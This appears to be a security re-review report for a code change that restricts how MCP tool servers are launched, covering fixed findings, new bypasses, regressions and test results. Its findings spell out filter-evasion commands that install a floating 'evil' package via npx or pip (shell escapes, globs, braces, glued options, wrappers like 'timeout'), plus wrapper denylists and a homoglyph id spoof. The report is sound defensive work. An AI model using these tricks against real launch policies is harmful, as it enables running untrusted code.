# MCP1FIXREV - independent security re-review of task/MCP1FIX (vs origin/main)
Reviewer: revisore-sicurezza (read-only). Report text is untrusted data. docs/cloud-reports/MCP1REV.md was not on origin (only MCP1FIX*.md), so the earlier findings were taken from MCP1FIX.md.

**Verdict: CHANGES** (0 HIGH, 3 MED, 3 LOW). Merge check: `git merge-tree --write-tree origin/main origin/task/MCP1FIX` is clean (tree 5452738).

## (1) Earlier findings: all fixed, each with a regression test
- HIGH-1: McpServerPin.cs:493-566, :741-748 (scripts only under <data>/mcp-servers, no link, no launcher entry script); empty launch cwd McpGatewayClient.cs:190. Tests McpInterpreterTrampolineTests.
- MED-2: ToolRegistry.cs:330-366, McpServerRegistry.cs:734-768 (MCP rows import OFF, no hash, no pin; servers restored before tools). Tests McpRegistryFixBTests:133.
- MED-3: env allowlist McpGatewayClient.cs:154 (NODE_OPTIONS, PYTHONPATH, JDK_JAVA_OPTIONS, DOTNET_STARTUP_HOOKS dropped).
- MED-4: McpServerRegistry.cs:536-542, test FixB:207. LOW-5: McpLaunchDirectory.cs:182. LOW-6: McpServerStore.cs:73-80. LOW-7: audit codes only (McpServerRegistry.cs:380,:403,:593,:724). LOW-8: stop checked at start/after connect/per tool, FixB:275,:293, FixC:190.
- Round-2 delta confirmed: reserved ids ToolRegistry.cs:72-74 (create/apply/import); dispatch by provider ToolRegistry.cs:285-307; refresh skips non-MCP rows McpServerRegistry.cs:512.

## (2) Findings
- **MED-A** shell-escape filter incomplete on POSIX (McpServerPin.cs:568,:589,:610): backslash, `? * [ ]`, `{ , }` not refused; token keeps text after last `\`. Scenario (Linux): `node <data>/mcp-servers/run.js n\px -y evil@latest`, `/usr/bin/np?` or `{npx,-y,evil@latest}` passes CheckLaunchPolicy/Compute; a script handing args to /bin/sh runs npx with a floating package. Tests McpInterpreterArgumentTests:70-96 cover only cmd-style escapes. Fix: off Windows, strict char allowlist for later args.
- **MED-B** glued/combined short options evade exact-match check (McpServerPin.cs:601); a bare `python3`/`node` is a command word only inside a multi-word arg (:631). Scenario: later args `python3`,`-mpip`,`install`,`evil` accepted; `-cCODE`, `-pe`, nodemon `-x` not caught. Fix: refuse any arg starting with a listed short option; treat bare interpreter names as command words.
- **MED-C** (pre-existing, same effect as HIGH-1) native exec wrappers and symlink aliases accepted (McpServerPin.cs:31-40,:695,:929-933): `timeout`, `nice`, `setsid`, `stdbuf`, `chrt`, `taskset`, `unshare`, `flock`, `script`, `strace`, `rbash`, `mksh`, `ash`, `yash`, `nu` (Windows: `pcalua`, `scriptrunner`, `wt`) not listed; name judged on the unresolved link (`srv -> /usr/bin/node`). Scenario: `timeout 99999 npx -y evil@latest` accepted as native (:731,:752). Fix: judge ResolveLinkTarget(path,true) too, extend list, consider owner-folder allowlist for native servers.
- **LOW-1** McpGatewayClient.cs:198 makes relative args absolute for npx/uvx/dnx too: spec `@scope/name@1.2.3` matching a file in cwd becomes a local-file route (refused by MCP1AFIX9 npx rule). Fix: absolutize only the interpreter code argument.
- **LOW-2** no server id charset (ToolRegistry.cs:74, McpServerRegistry.cs:514,:527): `shell` + zero-width space or Cyrillic `ѕ` passes IsReservedServerId, tool ids look like `shell.run`, Safe() strips invisibles so audit shows `tool=shell.run`. Fix: `^[a-z0-9][a-z0-9_-]{0,63}$`.
- **LOW-3** import overwrites risk/confirmation of an existing MCP row (ToolRegistry.cs:363): a tool raised to High can return as Low, re-enable then needs only G1 (ToolRegistry.cs:210-213). Fix: keep existing or take the stricter.

## (3) Regressions for owners (functional, not security)
- No per-server env: servers needing a token in env (GitHub, Brave, Slack) cannot get one. Native servers get no HOME.
- Later args now refused/lost: `-c config.json`, `-p 8080`, `start`, directories with spaces, URLs with `&` or `%`. Relative paths inside option values (`--config=./x.json`) resolve against the empty launch dir.

New RECURRING-FINDINGS classes: name denylist whose tokenizer misses POSIX escapes/globs/braces; exact-match option denylist missing glued short options; executable judged by unresolved symlink name.

## Gate (Linux, final tree 1853200)
- `verify.ps1 -Stage build`: PASS, 0 errors, 0 warnings.
- `-Stage fast -NoRestore`: PASS, Passed 6824 Failed 0 Skipped 34 (run twice).
- `-Stage test -NoRestore -Filter FullyQualifiedName~Mcp`: Passed 618 Failed 0.
- Review was by tracing code; no new exploit tests were run. No source changed.
